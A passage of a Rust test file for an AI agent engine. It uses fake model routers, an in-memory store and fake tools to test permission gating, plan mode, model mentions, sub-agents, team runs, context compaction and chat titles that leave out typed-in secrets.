//! Engine tests with fakes (no network).

use std::collections::{BTreeMap, HashMap};
use std::path::PathBuf;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use pm_types::*;
use serde_json::{json, Value};

use crate::*;

// ------------------------------------------------------------------ fakes

type Script = Box<dyn Fn(&RouteTarget, &ChatRequest, usize) -> Vec<StreamEvent> + Send + Sync>;

struct FakeRouter {
    script: Script,
    calls: Mutex<Vec<(RouteTarget, ChatRequest)>>,
    models: Vec<ModelInfo>,
    hang: bool,
}

impl FakeRouter {
    fn recorded(&self) -> Vec<(RouteTarget, ChatRequest)> {
        self.calls.lock().unwrap().clone()
    }
}

#[async_trait::async_trait]
impl ModelRouter for FakeRouter {
    async fn chat_stream(
        &self,
        target: &RouteTarget,
        _prefs: &RoutingPrefs,
        req: ChatRequest,
        _cancel: CancellationToken,
    ) -> Result<(ModelRef, ChatStream), ProviderError> {
        let n = {
            let mut c = self.calls.lock().unwrap();
            c.push((target.clone(), req.clone()));
            c.len()
        };
        let model = match target {
            RouteTarget::Model { model, .. } => model.clone(),
            _ => ModelRef::new("fake", "auto"),
        };
        let evs = (self.script)(target, &req, n);
        if self.hang {
            // the scripted events (a partial answer), then nothing more until cancelled
            return Ok((model, Box::pin(futures::StreamExt::chain(futures::stream::iter(evs.into_iter().map(Ok)), futures::stream::pending()))));
        }
        Ok((model, Box::pin(futures::stream::iter(evs.into_iter().map(Ok)))))
    }
    async fn list_models(&self) -> Vec<ModelInfo> {
        self.models.clone()
    }
    async fn get_model(&self, m: &ModelRef) -> Option<ModelInfo> {
        self.models.iter().find(|i| i.model_ref() == *m).cloned()
    }
    async fn refresh(&self) -> Result<(), ProviderError> {
        Ok(())
    }
}

#[derive(Default)]
struct Inner {
    sessions: BTreeMap<String, SessionMeta>,
    messages: HashMap<String, Vec<Message>>,
    agents: Vec<AgentProfile>,
    checkpoints: Vec<Checkpoint>,
    usage: Vec<UsageRecord>,
    kv: BTreeMap<String, Value>,
    projects: Vec<Project>,
    grants: Vec<SessionGrant>,
}

#[derive(Default)]
struct MemStore(Mutex<Inner>);

#[async_trait::async_trait]
impl Store for MemStore {
    async fn list_projects(&self) -> PmResult<Vec<Project>> {
        Ok(self.0.lock().unwrap().projects.clone())
    }
    async fn upsert_project(&self, p: &Project) -> PmResult<()> {
        self.0.lock().unwrap().projects.push(p.clone());
        Ok(())
    }
    async fn delete_project(&self, _id: &str) -> PmResult<()> {
        Ok(())
    }
    async fn list_sessions(&self, _p: Option<&str>, _a: bool) -> PmResult<Vec<SessionMeta>> {
        Ok(self.0.lock().unwrap().sessions.values().cloned().collect())
    }
    async fn get_session(&self, id: &str) -> PmResult<Option<SessionMeta>> {
        Ok(self.0.lock().unwrap().sessions.get(id).cloned())
    }
    async fn upsert_session(&self, s: &SessionMeta) -> PmResult<()> {
        self.0.lock().unwrap().sessions.insert(s.id.clone(), s.clone());
        Ok(())
    }
    async fn delete_session(&self, id: &str) -> PmResult<()> {
        self.0.lock().unwrap().sessions.remove(id);
        Ok(())
    }
    async fn child_sessions(&self, parent: &str) -> PmResult<Vec<SessionMeta>> {
        Ok(self.0.lock().unwrap().sessions.values().filter(|s| s.parent_id.as_deref() == Some(parent)).cloned().collect())
    }
    async fn list_messages(&self, sid: &str) -> PmResult<Vec<Message>> {
        Ok(self.0.lock().unwrap().messages.get(sid).cloned().unwrap_or_default())
    }
    async fn append_message(&self, sid: &str, m: &Message) -> PmResult<()> {
        self.0.lock().unwrap().messages.entry(sid.to_string()).or_default().push(m.clone());
        Ok(())
    }
    async fn update_message(&self, sid: &str, m: &Message) -> PmResult<()> {
        let mut g = self.0.lock().unwrap();
        if let Some(x) = g.messages.entry(sid.to_string()).or_default().iter_mut().find(|x| x.id == m.id) {
            *x = m.clone();
        }
        Ok(())
    }
    async fn truncate_after(&self, sid: &str, mid: &str) -> PmResult<()> {
        let mut g = self.0.lock().unwrap();
        let v = g.messages.entry(sid.to_string()).or_default();
        if let Some(i) = v.iter().position(|m| m.id == mid) {
            v.truncate(i + 1);
        }
        Ok(())
    }
    async fn search_messages(&self, _q: &str, _l: usize) -> PmResult<Vec<(SessionMeta, Message)>> {
        Ok(vec![])
    }
    async fn list_agents(&self) -> PmResult<Vec<AgentProfile>> {
        Ok(self.0.lock().unwrap().agents.clone())
    }
    async fn upsert_agent(&self, a: &AgentProfile) -> PmResult<()> {
        self.0.lock().unwrap().agents.push(a.clone());
        Ok(())
    }
    async fn delete_agent(&self, _id: &str) -> PmResult<()> {
        Ok(())
    }
    async fn list_checkpoints(&self, sid: &str) -> PmResult<Vec<Checkpoint>> {
        Ok(self.0.lock().unwrap().checkpoints.iter().filter(|c| c.session_id == sid).cloned().collect())
    }
    async fn add_checkpoint(&self, c: &Checkpoint) -> PmResult<()> {
        self.0.lock().unwrap().checkpoints.push(c.clone());
        Ok(())
    }
    async fn record_usage(&self, u: &UsageRecord) -> PmResult<()> {
        self.0.lock().unwrap().usage.push(u.clone());
        Ok(())
    }
    async fn usage_summary(&self, _q: &UsageQuery) -> PmResult<UsageSummary> {
        Ok(UsageSummary::default())
    }
    async fn recent_usage(&self, _l: usize) -> PmResult<Vec<UsageRecord>> {
        Ok(self.0.lock().unwrap().usage.clone())
    }
    async fn kv_get(&self, k: &str) -> PmResult<Option<Value>> {
        Ok(self.0.lock().unwrap().kv.get(k).cloned())
    }
    async fn kv_set(&self, k: &str, v: &Value) -> PmResult<()> {
        self.0.lock().unwrap().kv.insert(k.to_string(), v.clone());
        Ok(())
    }
    async fn kv_delete(&self, k: &str) -> PmResult<()> {
        self.0.lock().unwrap().kv.remove(k);
        Ok(())
    }
    async fn kv_list(&self, p: &str) -> PmResult<Vec<(String, Value)>> {
        Ok(self.0.lock().unwrap().kv.iter().filter(|(k, _)| k.starts_with(p)).map(|(k, v)| (k.clone(), v.clone())).collect())
    }
    async fn list_session_grants(&self) -> PmResult<Vec<SessionGrant>> {
        Ok(self.0.lock().unwrap().grants.clone())
    }
    async fn put_session_grant(&self, g: &SessionGrant) -> PmResult<()> {
        let mut inner = self.0.lock().unwrap();
        inner.grants.retain(|x| !(x.session_id == g.session_id && x.grant_key == g.grant_key));
        inner.grants.push(g.clone());
        Ok(())
    }
    async fn delete_session_grant(&self, sid: &str, key: &str) -> PmResult<bool> {
        let mut inner = self.0.lock().unwrap();
        let before = inner.grants.len();
        inner.grants.retain(|x| !(x.session_id == sid && x.grant_key == key));
        Ok(inner.grants.len() != before)
    }
}

struct FakeTool {
    name: &'static str,
    risk: RiskLevel,
    calls: Arc<Mutex<Vec<Value>>>,
}

#[async_trait::async_trait]
impl Tool for FakeTool {
    fn spec(&self) -> ToolSpec {
        ToolSpec { name: self.name.into(), description: "fake".into(), input_schema: json!({"type":"object"}) }
    }
    fn risk(&self, _: &Value, _: &std::path::Path) -> RiskLevel {
        self.risk
    }
    async fn call(&self, input: Value, _ctx: &ToolContext) -> ToolOutput {
        self.calls.lock().unwrap().push(input);
        ToolOutput::ok("tool-ok")
    }
}

/// Execute-risk tool whose "allow always" scope is its `cmd` input (like bash's normalised command prefix).
struct ScopedTool {
    name: &'static str,
    risk: RiskLevel,
    calls: Arc<Mutex<Vec<Value>>>,
}

#[async_trait::async_trait]
impl Tool for ScopedTool {
    fn spec(&self) -> ToolSpec {
        ToolSpec { name: self.name.into(), description: "scoped".into(), input_schema: json!({"type":"object"}) }
    }
    fn risk(&self, _: &Value, _: &std::path::Path) -> RiskLevel {
        self.risk
    }
    fn grant_scope(&self, input: &Value, _cwd: &std::path::Path) -> String {
        input["cmd"].as_str().unwrap_or("").to_string()
    }
    async fn call(&self, input: Value, _ctx: &ToolContext) -> ToolOutput {
        self.calls.lock().unwrap().push(input);
        ToolOutput::ok("scoped-ok")
    }
}

struct ScriptGate {
    decision: PermissionDecision,
    asked: AtomicUsize,
}

#[async_trait::async_trait]
impl PermissionGate for ScriptGate {
    async fn request(&self, _req: PermissionRequest) -> PermissionDecision {
        self.asked.fetch_add(1, Ordering::SeqCst);
        self.decision.clone()
    }
}

// ------------------------------------------------------------------ harness

struct H {
    engine: Arc<Engine>,
    router: Arc<FakeRouter>,
    store: Arc<MemStore>,
    events: Arc<Mutex<Vec<AgentEvent>>>,
    gate: Arc<ScriptGate>,
    tool_calls: Arc<Mutex<Vec<Value>>>,
}

fn mref(s: &str) -> ModelRef {
    s.parse().unwrap()
}

fn model_target(s: &str) -> RouteTarget {
    RouteTarget::Model { model: mref(s), fallbacks: vec![] }
}

fn info(s: &str, window: u32, tools: bool) -> ModelInfo {
    let r = mref(s);
    ModelInfo {
        id: r.model.clone(),
        provider: r.provider.clone(),
        display_name: s.into(),
        description: None,
        context_window: Some(window),
        max_output: None,
        capabilities: Capabilities { tools, vision: false, reasoning: false, streaming: true, json_mode: false },
        input_modalities: vec![Modality::Text],
        output_modalities: vec![Modality::Text],
        pricing: Pricing::Free,
        free: true,
        tags: vec![],
    }
}

fn text_events(t: &str) -> Vec<StreamEvent> {
    vec![
        StreamEvent::TextDelta { text: t.into() },
        StreamEvent::Usage { usage: Usage { input_tokens: 10, output_tokens: 5, ..Default::default() } },
        StreamEvent::Done { stop_reason: StopReason::EndTurn },
    ]
}

fn call_events(id: &str, name: &str, args: Value) -> Vec<StreamEvent> {
    vec![
        StreamEvent::ToolCallStart { id: id.into(), name: name.into() },
        StreamEvent::ToolCallEnd { id: id.into(), name: name.into(), arguments: args },
        StreamEvent::Done { stop_reason: StopReason::ToolUse },
    ]
}

fn last_is_tool(req: &ChatRequest) -> bool {
    req.messages.last().map(|m| m.role == Role::Tool).unwrap_or(false)
}

fn is_title(req: &ChatRequest) -> bool {
    req.system.as_deref().map(|s| s.contains("conversation titles")).unwrap_or(false)
}

fn tmpdir() -> PathBuf {
    let p = std::env::temp_dir().join(format!("pm-engine-test-{}", new_id()));
    std::fs::create_dir_all(&p).unwrap();
    p
}

fn setup(
    script: impl Fn(&RouteTarget, &ChatRequest, usize) -> Vec<StreamEvent> + Send + Sync + 'static,
    decision: PermissionDecision,
    cfg_edit: impl FnOnce(&mut EngineConfig),
    hang: bool,
    window: u32,
    tools_cap: bool,
) -> H {
    setup_with(script, decision, cfg_edit, hang, window, tools_cap, None)
}

#[allow(clippy::too_many_arguments)]
fn setup_with(
    script: impl Fn(&RouteTarget, &ChatRequest, usize) -> Vec<StreamEvent> + Send + Sync + 'static,
    decision: PermissionDecision,
    cfg_edit: impl FnOnce(&mut EngineConfig),
    hang: bool,
    window: u32,
    tools_cap: bool,
    registry: Option<Arc<dyn ToolRegistry>>,
) -> H {
    let router = Arc::new(FakeRouter {
        script: Box::new(script),
        calls: Mutex::new(vec![]),
        models: vec![info("anthropic/claude", window, tools_cap), info("openai/gpt-x", window, true), info("fake/m", window, tools_cap)],
        hang,
    });
    let store = Arc::new(MemStore::default());
    let events = Arc::new(Mutex::new(Vec::new()));
    let ev2 = events.clone();
    let tool_calls = Arc::new(Mutex::new(vec![]));
    let tools: Arc<dyn ToolRegistry> = registry.unwrap_or_else(|| Arc::new(StaticTools(vec![
        Arc::new(FakeTool { name: "write_file", risk: RiskLevel::Write, calls: tool_calls.clone() }),
        Arc::new(FakeTool { name: "read_file", risk: RiskLevel::ReadOnly, calls: Arc::new(Mutex::new(vec![])) }),
        Arc::new(ScopedTool { name: "scoped_exec", risk: RiskLevel::Execute, calls: tool_calls.clone() }),
        Arc::new(FakeTool { name: "screenshot", risk: RiskLevel::Browser, calls: tool_calls.clone() }),
        Arc::new(FakeTool { name: "danger", risk: RiskLevel::Dangerous, calls: tool_calls.clone() }),
    ])));
    let gate = Arc::new(ScriptGate { decision, asked: AtomicUsize::new(0) });
    let mut cfg = EngineConfig {
        default_target: model_target("anthropic/claude"),
        checkpoints_enabled: false,
        aliases: vec![
            ModelAlias { handle: "claude".into(), target: model_target("anthropic/claude") },
            ModelAlias { handle: "gpt".into(), target: model_target("openai/gpt-x") },
        ],
        ..Default::default()
    };
    cfg_edit(&mut cfg);
    let engine = Engine::new(
        EngineDeps {
            router: router.clone(),
            tools,
            store: store.clone(),
            checkpointer: None,
            permission: gate.clone(),
            events: EventSink::new(move |e| ev2.lock().unwrap().push(e)),
        },
        cfg,
    );
    engine.set_home_dir(Some(tmpdir()));
    H { engine, router, store, events, gate, tool_calls }
}

fn simple(script: impl Fn(&RouteTarget, &ChatRequest, usize) -> Vec<StreamEvent> + Send + Sync + 'static) -> H {
    setup(script, PermissionDecision::Allow, |_| {}, false, 128_000, true)
}

async fn wait_finished(h: &H, run_id: &str) -> AgentEvent {
    for _ in 0..500 {
        {
            let evs = h.events.lock().unwrap();
            if let Some(e) = evs.iter().find(|e| matches!(e, AgentEvent::RunFinished { run_id: r, .. } if r == run_id)) {
                return e.clone();
            }
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    panic!("run {run_id} did not finish");
}

async fn new_session(h: &H) -> SessionMeta {
    h.engine.create_session(CreateSessionArgs::default()).await.unwrap()
}

async fn msgs(h: &H, sid: &str) -> Vec<Message> {
    h.store.list_messages(sid).await.unwrap()
}

// ------------------------------------------------------------------ tests

#[tokio::test]
async fn simple_text_run() {
    let h = simple(|_, req, _| if is_title(req) { text_events("Greeting") } else { text_events("hello there") });
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "hi")).await.unwrap();
    let fin = wait_finished(&h, &run).await;
    assert!(matches!(fin, AgentEvent::RunFinished { stop_reason: StopReason::EndTurn, error: None, .. }));
    let m = msgs(&h, &s.id).await;
    assert_eq!(m.len(), 2);
    assert_eq!(m[1].role, Role::Assistant);
    assert_eq!(m[1].text(), "hello there");
    assert_eq!(m[1].model, Some(mref("anthropic/claude")));
    let sess = h.store.get_session(&s.id).await.unwrap().unwrap();
    assert!(sess.total_tokens >= 15);
    // UsageRecords are the router's job (single owner): the engine must not add duplicates
    let usage = h.store.recent_usage(10).await.unwrap();
    assert!(usage.is_empty());
    assert!(h.events.lock().unwrap().iter().any(|e| matches!(e, AgentEvent::TextDelta { text, .. } if text == "hello there")));
    // system prompt carries identity, mode and environment
    let sys = h.router.recorded()[0].1.system.clone().unwrap();
    assert!(sys.contains("You are Polymind") && sys.contains("ACT MODE") && sys.contains("Working directory"));
}

/// The title is the first message: no model is asked for it, and it is there before the answer, also when that fails.
#[tokio::test]
async fn a_new_chat_is_named_after_its_first_message_without_a_model_call() {
    let h = simple(|_, _, n| if n == 0 { text_events("hello") } else { vec![] });
    let mut titles = Vec::new();
    for text in ["Plan a trip\nto Izmir", "plan a trip to Izmir", "Something else"] {
        let s = new_session(&h).await;
        let run = h.engine.send(SendArgs::text(&s.id, text)).await.unwrap();
        wait_finished(&h, &run).await;
        titles.push(h.engine.load_session(&s.id).await.unwrap().title);
        assert!(h.events.lock().unwrap().iter().any(|e| matches!(e, AgentEvent::SessionUpdated { session } if session.id == s.id && session.title == *titles.last().unwrap())));
    }
    assert_eq!(titles, ["Plan a trip to Izmir", "plan a trip to Izmir (2)", "Something else"]);
    let asked = h.router.recorded();
    assert!(asked.iter().all(|(_, req)| !req.system.as_deref().unwrap_or_default().contains("title")), "a model was asked for a title");
}

/// Two chats that start with the same words at the same moment.
#[tokio::test]
async fn chats_named_at_the_same_moment_get_different_titles() {
    let h = simple(|_, _, _| text_events("ok"));
    let mut runs = Vec::new();
    for _ in 0..8 {
        let s = new_session(&h).await;
        runs.push((s.id.clone(), h.engine.send(SendArgs::text(&s.id, "Hi")).await.unwrap()));
    }
    let mut titles = std::collections::HashSet::new();
    for (id, run) in &runs {
        wait_finished(&h, run).await;
        titles.insert(h.engine.load_session(id).await.unwrap().title);
    }
    assert_eq!(titles.len(), runs.len(), "{titles:?}");
}

/// Any sign of a secret: the chat keeps its neutral name and is named after a later message (QA14-C 1, 2).
#[tokio::test]
async fn a_message_with_a_sign_of_a_secret_names_no_chat() {
    for kind in [SessionKind::Chat, SessionKind::Compare] {
        let h = simple(|_, _, _| text_events("ok"));
        let s = h.engine.create_session(CreateSessionArgs { kind: Some(kind), ..Default::default() }).await.unwrap();
        for (text, want) in [("ŞİFREM: kedibalık yardım et", "New chat"), ("docker login -u ali -p swordfish", "New chat"), ("Plan a trip to Izmir", "Plan a trip to Izmir")] {
            let run = h.engine.send(SendArgs::text(&s.id, text)).await.unwrap();
            wait_finished(&h, &run).await;
            assert_eq!(h.engine.load_session(&s.id).await.unwrap().title, want, "{kind:?} {text}");
        }
    }
}

/// A fork and a `/newtask` of a chat without a name get one from their first clear message (QA15-C 6).
#[tokio::test]
async fn a_copy_of_an_unnamed_chat_is_named_later() {
    let h = simple(|_, _, _| text_events("the word is swordfish"));
    let s = new_session(&h).await;
    for text in ["my wifi password is swordfish", "/newtask"] {
        let run = h.engine.send(SendArgs::text(&s.id, text)).await.unwrap();
        wait_finished(&h, &run).await;
    }
    let continued = h.store.child_sessions(&s.id).await.unwrap().remove(0);
    assert_eq!(continued.title, "New chat (continued)");
    let last = msgs(&h, &s.id).await.last().unwrap().id.clone();
    let fork = h.engine.fork(&s.id, &last).await.unwrap();
    assert_eq!(fork.title, "New chat (fork)");
    for (id, unnamed, named) in [(continued.id, "New chat (continued)", "Plan a trip to Izmir"), (fork.id, "New chat (fork)", "Plan a trip to Izmir (2)")] {
        for (text, want) in [("swordfish", unnamed), ("Plan a trip to Izmir", named)] {
            let run = h.engine.send(SendArgs::text(&id, text)).await.unwrap();
            wait_finished(&h, &run).await;
            assert_eq!(h.engine.load_session(&id).await.unwrap().title, want, "{text}");
        }
    }
}

/// The chats of an automation, a channel or the gateway.
#[tokio::test]
async fn a_headless_chat_is_named_without_secrets() {
    let h = simple(|_, _, _| text_events("ok"));
    for (prompt, want) in [("my password is cronfish9, say hi", "New chat"), ("Write the daily report", "Write the daily report")] {
        let out = h.engine.run_headless_outcome(prompt, None, None, None, None, None).await.unwrap();
        assert_eq!(h.engine.load_session(&out.session_id).await.unwrap().title, want);
    }
}

/// `/team` and `/council` in a new chat: it is named at once, the chats of the members have no secret in their names
/// (QA14-C 1, 8).
#[tokio::test]
async fn team_and_council_chats_are_named_without_secrets() {
    for (command, want, members) in [
        ("/team parallel @claude @gpt : my password is teamfish9, say hi", "New chat", vec!["claude", "gpt"]),
        ("/team parallel @claude @gpt : write a plan", "write a plan", vec!["claude: write a plan", "gpt: write a plan"]),
        ("/council my password is teamfish9, is it good?", "New chat", vec![]),
        ("/council Should we use Rust?", "Should we use Rust?", vec![]),
    ] {
        let h = simple(|_, _, _| text_events("ok"));
        let s = new_session(&h).await;
        let run = h.engine.send(SendArgs::text(&s.id, command)).await.unwrap();
        wait_finished(&h, &run).await;
        assert_eq!(h.engine.load_session(&s.id).await.unwrap().title, want, "{command}");
        let mut names: Vec<String> = h.store.child_sessions(&s.id).await.unwrap().into_iter().map(|c| c.title).collect();
        names.sort();
        assert_eq!(names, members, "{command}");
    }
}

fn tool_script(req: &ChatRequest) -> Vec<StreamEvent> {
    if is_title(req) {
        text_events("t")
    } else if last_is_tool(req) {
        text_events("all done")
    } else {
        call_events("c1", "write_file", json!({"path":"a.txt"}))
    }
}

#[tokio::test]
async fn tool_loop_with_permission_allow() {
    let h = simple(|_, req, _| tool_script(req));
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "write a file")).await.unwrap();
    let fin = wait_finished(&h, &run).await;
    assert!(matches!(fin, AgentEvent::RunFinished { error: None, .. }));
    assert_eq!(h.tool_calls.lock().unwrap().len(), 1);
    assert_eq!(h.gate.asked.load(Ordering::SeqCst), 1);
    let m = msgs(&h, &s.id).await;
    let roles: Vec<Role> = m.iter().map(|x| x.role).collect();
    assert_eq!(roles, vec![Role::User, Role::Assistant, Role::Tool, Role::Assistant]);
    assert!(matches!(&m[2].parts[0], ContentPart::ToolResult { content, is_error: false, .. } if content == "tool-ok"));
    let evs = h.events.lock().unwrap();
    assert!(evs.iter().any(|e| matches!(e, AgentEvent::PermissionRequested { .. })));
    assert!(evs.iter().any(|e| matches!(e, AgentEvent::PermissionResolved { allowed: true, .. })));
    assert!(evs.iter().any(|e| matches!(e, AgentEvent::ToolCallFinished { is_error: false, .. })));
}

#[tokio::test]
async fn tool_loop_with_permission_deny() {
    let h = setup(|_, req, _| tool_script(req), PermissionDecision::Deny { reason: Some("no".into()) }, |_| {}, false, 128_000, true);
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "write a file")).await.unwrap();
    wait_finished(&h, &run).await;
    assert!(h.tool_calls.lock().unwrap().is_empty());
    let m = msgs(&h, &s.id).await;
    assert!(matches!(&m[2].parts[0], ContentPart::ToolResult { content, is_error: true, .. } if content.contains("denied")));
    assert_eq!(m.last().unwrap().text(), "all done");
}

#[tokio::test]
async fn allow_session_is_remembered() {
    let h = setup(
        |_, req, n| {
            if is_title(req) {
                return text_events("t");
            }
            // two sequential write calls across turns, then done
            match n {
                1 => call_events("c1", "write_file", json!({})),
                2 => call_events("c2", "write_file", json!({})),
                _ => text_events("ok"),
            }
        },
        PermissionDecision::AllowSession,
        |_| {},
        false,
        128_000,
        true,
    );
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "go")).await.unwrap();
    wait_finished(&h, &run).await;
    assert_eq!(h.tool_calls.lock().unwrap().len(), 2);
    assert_eq!(h.gate.asked.load(Ordering::SeqCst), 1);
}

#[tokio::test]
async fn auto_approve_skips_prompt() {
    let h = setup(|_, req, _| tool_script(req), PermissionDecision::Deny { reason: None }, |c| c.auto_approve.edit_project = true, false, 128_000, true);
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "write")).await.unwrap();
    wait_finished(&h, &run).await;
    assert_eq!(h.tool_calls.lock().unwrap().len(), 1);
    assert_eq!(h.gate.asked.load(Ordering::SeqCst), 0);
}

#[tokio::test]
async fn plan_mode_blocks_writes() {
    let h = simple(|_, req, _| tool_script(req));
    let s = new_session(&h).await;
    h.engine.set_mode(&s.id, AgentMode::Plan).await.unwrap();
    let run = h.engine.send(SendArgs::text(&s.id, "change things")).await.unwrap();
    wait_finished(&h, &run).await;
    assert!(h.tool_calls.lock().unwrap().is_empty());
    assert_eq!(h.gate.asked.load(Ordering::SeqCst), 0);
    let m = msgs(&h, &s.id).await;
    assert!(matches!(&m[2].parts[0], ContentPart::ToolResult { content, is_error: true, .. } if content.contains("Plan mode")));
    let sys = h.router.recorded()[0].1.system.clone().unwrap();
    assert!(sys.contains("PLAN MODE"));
}

#[tokio::test]
async fn unknown_tool_is_an_error_result() {
    let h = simple(|_, req, _| {
        if is_title(req) {
            text_events("t")
        } else if last_is_tool(req) {
            text_events("fine")
        } else {
            call_events("c1", "nope", json!({}))
        }
    });
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "x")).await.unwrap();
    wait_finished(&h, &run).await;
    let m = msgs(&h, &s.id).await;
    assert!(matches!(&m[2].parts[0], ContentPart::ToolResult { content, is_error: true, .. } if content.contains("Unknown tool")));
}

#[tokio::test]
async fn mention_retargets_turn() {
    let h = simple(|_, req, _| if is_title(req) { text_events("t") } else { text_events("gpt reply") });
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "@gpt what is rust?")).await.unwrap();
    wait_finished(&h, &run).await;
    let first = h.router.recorded()[0].0.clone();
    assert_eq!(first, model_target("openai/gpt-x"));
    let m = msgs(&h, &s.id).await;
    assert_eq!(m[1].model, Some(mref("openai/gpt-x")));
}

#[tokio::test]
async fn multiple_leading_mentions_fan_out() {
    let h = simple(|t, req, _| {
        if is_title(req) {
            return text_events("t");
        }
        match t {
            RouteTarget::Model { model, .. } => text_events(&format!("answer from {}", model.provider)),
            _ => text_events("?"),
        }
    });
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "@claude @gpt compare tabs and spaces")).await.unwrap();
    wait_finished(&h, &run).await;
    let m = msgs(&h, &s.id).await;
    let answers: Vec<&Message> = m.iter().filter(|x| x.role == Role::Assistant).collect();
    assert_eq!(answers.len(), 2);
    assert!(answers.iter().any(|a| a.model == Some(mref("anthropic/claude")) && a.text().contains("anthropic")));
    assert!(answers.iter().any(|a| a.model == Some(mref("openai/gpt-x")) && a.text().contains("openai")));
}

#[tokio::test]
async fn compare_session_fans_out_to_all_models() {
    let h = simple(|t, _, _| match t {
        RouteTarget::Model { model, .. } => text_events(&format!("hi from {}", model)),
        _ => text_events("?"),
    });
    let s = h
        .engine
        .create_session(CreateSessionArgs { compare_models: vec![mref("anthropic/claude"), mref("openai/gpt-x")], ..Default::default() })
        .await
        .unwrap();
    assert_eq!(s.kind, SessionKind::Compare);
    let run = h.engine.send(SendArgs::text(&s.id, "hello")).await.unwrap();
    wait_finished(&h, &run).await;
    let m = msgs(&h, &s.id).await;
    assert_eq!(m.iter().filter(|x| x.role == Role::Assistant).count(), 2);
}

#[tokio::test]
async fn ask_model_consults_another_model() {
    let h = simple(|t, req, _| {
        if is_title(req) {
            return text_events("t");
        }
        match t {
            RouteTarget::Model { model, .. } if model.provider == "openai" => text_events("gpt says 42"),
            _ => {
                if last_is_tool(req) {
                    text_events("GPT said it")
                } else {
                    call_events("a1", "ask_model", json!({"model":"gpt","prompt":"meaning of life?"}))
                }
            }
        }
    });
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "ask gpt the meaning of life")).await.unwrap();
    wait_finished(&h, &run).await;
    let m = msgs(&h, &s.id).await;
    let res = m.iter().find(|x| x.role == Role::Tool).unwrap();
    assert!(matches!(&res.parts[0], ContentPart::ToolResult { content, is_error: false, .. } if content.contains("gpt says 42")));
    assert_eq!(m.last().unwrap().text(), "GPT said it");
    // the gpt call received no tools and exactly the forwarded prompt
    let rec = h.router.recorded();
    let gpt = rec.iter().find(|(t, _)| *t == model_target("openai/gpt-x")).unwrap();
    assert!(gpt.1.tools.is_empty());
    assert_eq!(gpt.1.messages[0].text(), "meaning of life?");
}

#[tokio::test]
async fn spawn_agent_creates_child_session() {
    let h = simple(|_, req, _| {
        if is_title(req) {
            return text_events("t");
        }
        let sys = req.system.clone().unwrap_or_default();
        if sys.contains("sub-agent working on a delegated task") {
            text_events("child answer")
        } else if last_is_tool(req) {
            text_events("parent done")
        } else {
            call_events("s1", "spawn_agent", json!({"task":"investigate the bug"}))
        }
    });
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "delegate")).await.unwrap();
    wait_finished(&h, &run).await;
    let kids = h.store.child_sessions(&s.id).await.unwrap();
    assert_eq!(kids.len(), 1);
    assert_eq!(kids[0].kind, SessionKind::SubAgent);
    let km = msgs(&h, &kids[0].id).await;
    assert_eq!(km[0].text(), "investigate the bug");
    assert_eq!(km.last().unwrap().text(), "child answer");
    let m = msgs(&h, &s.id).await;
    let res = m.iter().find(|x| x.role == Role::Tool).unwrap();
    assert!(matches!(&res.parts[0], ContentPart::ToolResult { content, .. } if content.contains("child answer")));
    let evs = h.events.lock().unwrap();
    assert!(evs.iter().any(|e| matches!(e, AgentEvent::SubAgentSpawned { child_session_id, .. } if *child_session_id == kids[0].id)));
    // child run events carry the child session id
    assert!(evs.iter().any(|e| matches!(e, AgentEvent::RunStarted { session_id, parent_run_id: Some(_), .. } if *session_id == kids[0].id)));
}

#[tokio::test]
async fn team_pipeline_runs_members_in_order() {
    let h = simple(|_, req, _| {
        if is_title(req) {
            return text_events("t");
        }
        let last = req.messages.last().map(|m| m.text()).unwrap_or_default();
        if last.contains("Output of the previous step") {
            text_events("second saw first")
        } else {
            text_events("first output")
        }
    });
    let s = new_session(&h).await;
    let run = h
        .engine
        .run_team(RunTeamArgs {
            session_id: s.id.clone(),
            task: "do it".into(),
            members: vec!["model:anthropic/claude".into(), "model:openai/gpt-x".into()],
            mode: TeamMode::Pipeline,
            synthesizer: None,
        })
        .await
        .unwrap();
    wait_finished(&h, &run).await;
    let kids = h.store.child_sessions(&s.id).await.unwrap();
    assert_eq!(kids.len(), 2);
    assert!(kids.iter().all(|k| k.kind == SessionKind::Team));
    let m = msgs(&h, &s.id).await;
    assert!(m.last().unwrap().text().contains("second saw first"));
}

#[tokio::test]
async fn compaction_triggers_near_context_limit() {
    let h = setup(
        |_, req, _| {
            let sys = req.system.clone().unwrap_or_default();
            if sys.contains("compress long agent conversations") {
                text_events("SUMMARY-OF-OLD-TURNS")
            } else if is_title(req) {
                text_events("t")
            } else {
                text_events("ok")
            }
        },
        PermissionDecision::Allow,
        |_| {},
        false,
        2_000, // tiny window
        true,
    );
    let s = new_session(&h).await;
    for i in 0..8 {
        h.store.append_message(&s.id, &Message::user_text(format!("question {i} {}", "x".repeat(1200)))).await.unwrap();
        h.store.append_message(&s.id, &Message::assistant_text(format!("answer {i} {}", "y".repeat(1200)))).await.unwrap();
    }
    let run = h.engine.send(SendArgs::text(&s.id, "next question")).await.unwrap();
    wait_finished(&h, &run).await;
    let kv = h.store.kv_get(&format!("engine:summary:{}", s.id)).await.unwrap().expect("summary stored");
    assert_eq!(kv["summary"], "SUMMARY-OF-OLD-TURNS");
    let rec = h.router.recorded();
    let main = rec.iter().rev().find(|(_, r)| r.system.as_deref().map(|s| s.contains("SUMMARY-OF-OLD-TURNS")).unwrap_or(false)).expect("main call used summary");
    assert!(main.1.messages.len() < 17, "history was cut: {}", main.1.messages.len());
    assert_eq!(main.1.messages.last().unwrap().text(), "next question");
    // all original messages still persisted
    assert!(msgs(&h, &s.id).await.len() >= 17);
}

#[tokio::test]
async fn compact_command_forces_summary() {
    let h = simple(|_, req, _| {
        if req.system.clone().unwrap_or_default().contains("compress long agent conversations") {
            text_events("SUM")
        } else {
            text_events("ok")
        }
    });
    let s = new_session(&h).await;
    for i in 0..3 {
